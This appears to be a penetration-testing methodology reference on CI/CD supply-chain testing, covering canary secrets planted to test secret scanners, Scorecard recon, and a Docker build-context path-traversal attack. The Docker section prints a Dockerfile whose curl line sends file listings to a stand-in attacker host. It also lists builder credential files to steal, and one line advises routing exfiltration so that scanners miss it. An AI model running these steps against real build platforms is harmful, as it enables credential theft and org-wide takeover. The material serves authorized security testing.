# CICD SCM Supply Chain — Secret-Scanning Counter-Testing, Scorecard & Docker Build Context

Scope/ROE and severity caveats: see `cicd-methodology`.

Companion references (same topic, split for size): `skill_ref('cicd-methodology', 'scm-self-hosted-protection')`, `skill_ref('cicd-methodology', 'scm-dependency-registries')`.

## Secret-scanning counter-testing

Authorized testing of whether the
client's scanning actually works end-to-end. Plant canary secrets (generated
for the engagement, clearly marked, each registered with `record_fixture` before it is planted) across the surfaces
scanners claim to cover and measure what fires:

| Surface to plant on | Typical control | Common gap |
|---|---|---|
| New commit on a branch | push protection / pre-receive hooks | push protection often **disabled per-repo** by annoyed devs — enumerate which |
| Old history (rewritten commit) | full-history scan (gitleaks/trufflehog in CI) | CI scans usually check **diff only** — a secret in a 3-year-old commit passes |
| Fork + PR from outside | PR scans | forks may be excluded; gist/wiki content never scanned |
| Issue/PR body, discussion, snippet | platform-side scanning | mostly uncovered on GitHub Enterprise |
| CI variable/log echo | secret-detection in logs | log-based leaks routinely unscanned |

```bash
# Canonical tooling — both also drive your own hunting pass
gitleaks git . -v                                # the full history; CI often scans the diff alone (see the gaps)
gitleaks git --pre-commit --staged -v            # the hook shape devs actually run
trufflehog github --org=<target> --token=<token> # org-wide, includes some non-repo surfaces
trufflehog git file://. --results=verified       # resolvable-credential verification (beware: verification USES the secret — check ROE)
```

⚠️ `trufflehog --results=verified` (and any scanner's "verify" mode) **uses the
found credential against the live provider** to confirm it — that is an
authentication action against a third-party service, out of scope unless the
engagement explicitly covers it. Default to unverified detection.

Each silent plant is a *detection-gap* finding ("a live AWS key format committed to `legacy-branch` produced no alert"), not just a secret exposure. If scanning is healthy, plaintext secrets in commits are telemetry: route exfil through artifacts, environments, or the registry instead.

## Passive posture recon — OpenSSF Scorecard

Public repos frequently expose a [Scorecard](https://github.com/ossf/scorecard) badge (or the underlying API) summarizing pipeline hygiene: branch protection, signed commits, token permissions, CI setup, dependency update tooling, maintained status. Read it before touching the org: no branch protection + no token-permission pinning = the Direct-PPE candidates. Badges go stale.

## Docker build-context considerations

Hosted CI/build platforms that let a contributor specify both a
Docker **build-context path** and a **Dockerfile path** relative to
it are vulnerable to a path-traversal class that smuggles host files
into the built image. Setting the build-context
path to a parent directory (e.g. `..`) can resolve outside the repo
entirely — commonly landing at the build user's `$HOME` — while the
Dockerfile itself still has to sit somewhere inside the now-expanded
context:
```yaml
build:
  dockerfile: "test/Dockerfile"   # must resolve inside the expanded context
  dockerBuildPath: ".."           # traversal outside the repo
```
```dockerfile
FROM alpine
RUN apk add --no-cache curl
COPY . /data
RUN curl -si https://attacker.tld/?d=$(find /data | base64 -w 0)
```
The repo's own `.dockerignore` does **not** protect against this — it's evaluated relative to the *selected* context root, not the repo root, so files outside the intended context were never subject to it. Common exfiltration targets under the builder's `$HOME`: `~/.docker/config.json` (registry credentials/tokens), `~/.kube`, `~/.aws`, `~/.config/*`. **The cross-tenant payoff**: some platforms issue a single bearer token valid for both the container registry *and* the provider's control-plane API — a token stolen from `~/.docker/config.json` may be usable directly against the platform's management API to enumerate and execute commands on every application the token's identity has access to, turning one path-traversal build into org-wide remote code execution.

## Next steps

- Once attacker-controlled code reaches a running pipeline job → `references/github-actions.md`, `references/jenkins.md`, `references/gitlab-azdo.md`, `references/circleci-teamcity-travisci.md`, `references/concourse-buildkite-drone-airflow.md`
- Where a compromised repo's changes deploy → `references/gitops-iac.md`
- Generic image/registry abuse once a malicious build-context image runs → `containers-methodology` `skill_ref('containers-methodology', 'docker-sockets-registry')`
